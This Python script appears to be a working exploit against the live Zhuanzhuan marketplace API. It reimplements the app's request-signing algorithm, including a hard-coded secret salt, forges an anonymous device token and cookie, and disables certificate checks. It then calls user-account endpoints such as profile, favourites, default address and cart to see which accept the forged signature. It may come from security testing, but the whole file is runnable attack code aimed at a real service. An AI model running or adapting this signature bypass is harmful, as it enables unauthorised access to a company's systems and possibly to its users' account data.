#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""用户级接口验证 (匿名伪造凭据+签名链): 判定签名绕过影响面。"""
import hashlib, json, sys, time, uuid
from urllib.parse import quote_plus, urlencode
import requests, urllib3
urllib3.disable_warnings()

SKIP_PARAM = {"logId","reqUid","logStr","clientIp","version","appType","token",
              "UPLOADED_LOGFILE_KEY","UPLOADED_LOGFILE_NAME","lat","lon",
              "headerMap","cookieMap","realUrl"}
def is_legal(s):
    if s is None or len(s) > 1024 or s in SKIP_PARAM: return False
    return all((c.isalnum() or c == '_') for c in s) and len(s) > 0
def get_sort_params(params):
    sb = ""
    for k in sorted(params.keys()):
        if k: sb += k + "=" + ("" if params.get(k) is None else str(params[k]))
    return quote_plus(sb, safe="-_.*")
def make_stream(payload, device_id):
    n, m = len(payload), len(device_id)
    return bytes(payload[(2*i) % n] ^ device_id[(2*i+1) % m] for i in range(n))
def native_get_sign(payload, device_id):
    data = payload.encode("utf-8"); did = device_id.encode("utf-8")
    stream = make_stream(data, did)
    return "%032x" % int.from_bytes(hashlib.md5(stream + b"smiletozz").digest(), "big")
def build_sign(headers, body, query, dev, zztk=""):
    reqT = str(int(time.time()*1000)); m = {}
    for name in headers:
        if name.lower() == "cookie": continue
        if is_legal(name) and headers.get(name) is not None: m[name] = headers[name]
    m["zztk"] = zztk; m["zzReqT"] = reqT
    for k, v in body.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined": m[k] = v
    for k, v in query.items():
        if is_legal(k) and v is not None and v != "null" and v != "undefined": m[k] = v
    ap = "|".join(m.keys()); sp = get_sort_params(m)
    return ap, (native_get_sign(sp, dev) if sp else ""), reqT

class ZZ:
    def __init__(self):
        self.dev = uuid.uuid4().hex.upper()[:32]
        self.s = requests.Session()
        r = self.s.get("https://app.zhuanzhuan.com/api/getsearchword",
                       headers={"User-Agent":"Dalvik/2.1.0 (Linux; U; Android 12; HONOR)"}, timeout=15, verify=False)
        self.id58 = self.s.cookies.get("id58","")
    def call(self, path, body=None, query=None, method="POST", name=""):
        url = "https://app.zhuanzhuan.com" + path
        h = {"User-Agent":"Dalvik/2.1.0 (Linux; U; Android 12; HONOR SDY-AN00 Build/SKQ1.220521.001)",
             "Accept":"application/json","Accept-Encoding":"gzip","Connection":"keep-alive",
             "Host":"app.zhuanzhuan.com","Content-Type":"application/x-www-form-urlencoded; charset=utf-8"}
        body = body or {}; query = query or {}
        ap, sign, reqT = build_sign(h, body, query, self.dev)
        fu = url + ("?" if query else "") + urlencode(query)
        fh = dict(h); fh["Cookie"] = f"id58={self.id58}; tk={self.dev}"
        fh["zzReqAllParam"] = ap; fh["zzReqSign"] = sign; fh["zzReqT"] = reqT; fh["zzht"] = "a_15"
        try:
            r = (requests.post(fu, data=body, headers=fh, timeout=20, verify=False) if method=="POST"
                 else requests.get(fu, headers=fh, timeout=20, verify=False))
            try:
                j = r.json()
                rc = j.get("respCode", j.get("code", j.get("errno","?")))
                prev = json.dumps(j, ensure_ascii=False)[:300]
                vd = f"PASS(rc={rc})" if str(rc) in ("0","200","0000","success") else f"CODE={rc}"
            except Exception:
                vd = f"HTTP{r.status_code}"; prev = r.text[:180]
            print(f"[{vd}] {name}\n    {path}\n    body={json.dumps(body,ensure_ascii=False)[:100]}\n    resp: {prev}\n")
        except Exception as e:
            print(f"[ERR] {name}: {e}\n")

if __name__ == "__main__":
    z = ZZ(); print("anon id58:", z.id58, "dev:", z.dev); print("="*70)
    now = str(int(time.time()*1000))
    z.call("/zzx/transfer/getmyprofilev3", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="my profile v3")
    z.call("/zz/v2/zzusercenter/get", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="usercenter get")
    z.call("/zz/v2/zzinfologic/getmyloveinfosv5", {"requestmark":now,"sessionStr":'{"pageName":"favorite","page":1}',"pagesize":"20"}, name="my favorites v5")
    z.call("/zz/transfer/recommendbyuser", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="recommend by user")
    z.call("/api/ptuserlogic/get", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="ptuserlogic get")
    z.call("/api/zzuser/makedefaultaddress", {"requestmark":now,"sessionStr":'{"pageName":"addr","page":1}'}, name="makedefaultaddress")
    z.call("/zzopen/ptuserlogic/getmymien", {"requestmark":now,"sessionStr":'{"pageName":"mine","page":1}'}, name="get my mien")
    z.call("/api/aplum_user_zzmall/cart/count", {"requestmark":now,"sessionStr":'{"pageName":"cart","page":1}'}, name="cart count")